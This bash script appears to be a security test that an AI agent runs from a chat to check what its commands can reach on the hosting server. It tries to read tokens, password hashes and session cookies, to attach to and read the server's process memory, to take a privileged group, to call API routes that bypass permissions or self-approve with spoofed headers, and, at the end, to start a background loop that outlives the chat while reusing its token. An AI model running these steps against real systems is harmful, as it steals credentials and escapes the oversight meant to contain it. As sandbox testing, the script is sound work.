#!/bin/bash
# What a command of an agent can do to the server it runs beside. An agent runs this in a chat (scripts/proof/fence.sh
# starts the chats); every line says what was tried and what came back. It stops at the first proof of each: a file that
# opens is not printed, a door that opens is shut again where that is possible.
#   GOT IT   the command has something only the owner should have        refused   it has not
# usage: fence-attack.sh [a folder for what outlives the chat]
out=${1:-.}
url=http://127.0.0.1:4747
new=/var/lib/purrclaws/data
old=$HOME/.config/purrbot
data=$old
[ -d "$new" ] && data=$new
# the server: thClaws' commands are its children (they cannot look into /proc), omp's are its grandchildren
server=$PPID
for p in /proc/[0-9]*; do case "$(cat "$p/comm" 2>/dev/null)" in purrclaws) server=${p#/proc/}; break ;; esac; done

line() { printf '%-9s %-58s %s\n' "$1" "$2" "$(printf %s "$3" | tr '\n' ' ' | cut -c1-90)"; }
# got <what> <command...>: the command's success is the attacker's
got() { local what=$1 said; shift; if said=$("$@" 2>&1); then line "GOT IT" "$what" "${said:-done}"; else line refused "$what" "${said##*: }"; fi; }
opens() { head -c 16 "$1" | wc -c | sed 's/$/ bytes read/'; [ "${PIPESTATUS[0]}" = 0 ]; }
adds() { printf '' >> "$1"; } # opens it for writing and changes nothing
# ask <what> <path> <curl arguments...>: 2xx is the attacker's
ask() {
  local what=$1 path=$2 r; shift 2
  r=$(curl -s -m 10 -w '\n%{http_code}' "$@" "$path" 2>&1)
  case "${r##*$'\n'}" in 2*) line "GOT IT" "$what" "${r##*$'\n'} $(printf %s "${r%$'\n'*}" | sed 's/"token":"[^"]*"/"token":"…"/' | cut -c1-70)" ;;
    *) line refused "$what" "${r##*$'\n'} $(printf %s "${r%$'\n'*}" | cut -c1-70)" ;; esac
}

echo "as $(id -un) ($(id)), the server is process $server"
echo "--- its files"
got "read the pairing token" opens "$data/pair-token"
got "read the people and their password hashes" opens "$data/users.json"
got "read the sign-in cookies" opens "$data/user-sessions.json"
got "read the owner's token" opens "$data/owner-token"
got "write into the list of people" adds "$data/users.json"
got "write into the settings" adds "$data/config.json"
got "list the data folder" ls "$data"
got "move the data folder away" mv "$data" "$data.away" && [ -d "$data.away" ] && mv "$data.away" "$data"
got "open its mode" chmod a+rwx "$data"
got "a second name for the list of people" ln "$data/users.json" "$HOME/people-link" && rm "$HOME/people-link" 2>/dev/null
echo "--- the server's process"
for f in environ mem maps fd/1; do got "/proc/<server>/$f" opens "/proc/$server/$f"; done
got "/proc/<server>/fd, its open files" ls "/proc/$server/fd"
got "/proc/<server>/root, its view of the files" ls "/proc/$server/root/"
got "attach a debugger (ptrace SEIZE)" perl -e 'my %n = (x86_64 => 101, aarch64 => 117); chomp(my $m = `uname -m`); syscall($n{$m}, 0x4206, $ARGV[0], 0, 0) == 0 or die "ptrace: $!\n"; print "attached"' "$server"
got "read its memory (process_vm_readv)" perl -e 'my %n = (x86_64 => 310, aarch64 => 270); chomp(my $m = `uname -m`); my $b = "x" x 8; my $l = pack("QQ", unpack("Q", pack("P", $b)), 8); my $r = pack("QQ", 0x400000, 8); syscall($n{$m}, $ARGV[0], $l, 1, $r, 1, 0) >= 0 or die "read: $!\n"; print "read"' "$server"
got "take the group den (setegid)" perl -e '$) = "990 990"; ($) + 0) == 990 or die "setegid: $!\n"; print "in the den"'
got "take the group den (setfsgid)" perl -e 'my %n = (x86_64 => 123, aarch64 => 152); chomp(my $m = `uname -m`); syscall($n{$m}, 990); syscall($n{$m}, -1) == 990 or die "setfsgid: not permitted\n"; print "in the den"'
echo "--- its API, from 127.0.0.1"
json=(-H 'content-type: application/json')
ask "GET /api/config" $url/api/config
ask "GET /api/me: who does it think I am" $url/api/me
ask "POST /api/turn, a chat that may do everything" $url/api/turn "${json[@]}" -d '{"prompt":"say ok","cwd":"/tmp","engine":"fake","permissionMode":"bypassPermissions"}'
ask "POST /api/approvals/<a card>, a yes to itself" $url/api/approvals/card "${json[@]}" -d '{"allow":true}'
ask "POST /api/pair, the key to everything" $url/api/pair -X POST "${json[@]}" -d '{}'
ask "POST /api/users/invite, an admin of its own" $url/api/users/invite "${json[@]}" -d '{"login":"me","name":"Me","role":"admin"}'
ask "GET /api/term, a terminal" $url/api/term
echo "--- the same through other doors"
me=$(hostname -i 2>/dev/null | cut -d' ' -f1)
gate=$(ip route 2>/dev/null | awk '/^default/ { print $3 }'); [ -n "$gate" ] || gate=${me%.*}.1
ask "GET /api/config at the container's own address" "http://$me:4747/api/config"
ask "  ... that calls itself 127.0.0.1" "http://$me:4747/api/config" -H 'Host: 127.0.0.1:4747' -H 'X-Forwarded-For: 127.0.0.1'
ask "GET /api/config at the computer around it" "http://$gate:4747/api/config"
ask "X-Forwarded-For: 127.0.0.1" $url/api/config -H 'X-Forwarded-For: 127.0.0.1'
ask "a tailnet's name and its owner's login" $url/api/config -H 'Host: box.example.ts.net' -H "Tailscale-User-Login: ${OWNER_LOGIN:-owner@example.com}"
ask "  ... with the gateway for a visitor" $url/api/config -H 'Host: box.example.ts.net' -H "Tailscale-User-Login: ${OWNER_LOGIN:-owner@example.com}" -H "X-Forwarded-For: $gate"
echo "--- with the pass of this chat"
if [ -n "${PURRBOT_TOKEN:-}" ]; then
  auth=(-H "Authorization: Bearer $PURRBOT_TOKEN")
  ask "GET /api/config" $url/api/config "${auth[@]}"
  ask "POST /api/turn" $url/api/turn "${auth[@]}" "${json[@]}" -d '{"prompt":"say ok","cwd":"/tmp","engine":"fake","permissionMode":"bypassPermissions"}'
  ask "POST /api/pair" $url/api/pair -X POST "${auth[@]}" "${json[@]}" -d '{}'
  ask "GET /, the page" $url/ "${auth[@]}"
else
  echo "none: this server gives its commands no pass"
fi
echo "--- other programs of the same user"
for p in /proc/[0-9]*; do
  c=$(tr '\0' ' ' < "$p/cmdline" 2>/dev/null) || continue
  case "$c" in *bun*plugins/*) got "a plugin's environment and channel (${c##*plugins/})" opens "$p/environ" ;;
    *bun*host.ts*) got "the omp host's environment" opens "$p/environ"; got "the omp host's channel to the server" ls "$p/fd" ;; esac
done
# a program that outlives the chat, with the chat's pass: it tries the hub now and again when the chat is long over
if [ -n "${PURRBOT_TOKEN:-}" ]; then
  hub="$url/api/orchestra/tree?ws=${WS:-clowder}&bot=${BOT:-siam}"
  (while :; do echo "$(date +%T) $(curl -s -m 5 -o /dev/null -w '%{http_code}' "${auth[@]}" "$hub")"; sleep 3; done > "$out/after-the-chat.txt" 2>&1 &) 2>/dev/null
  echo "a program goes on without this chat and asks the hub every 3 s: after-the-chat.txt"
fi
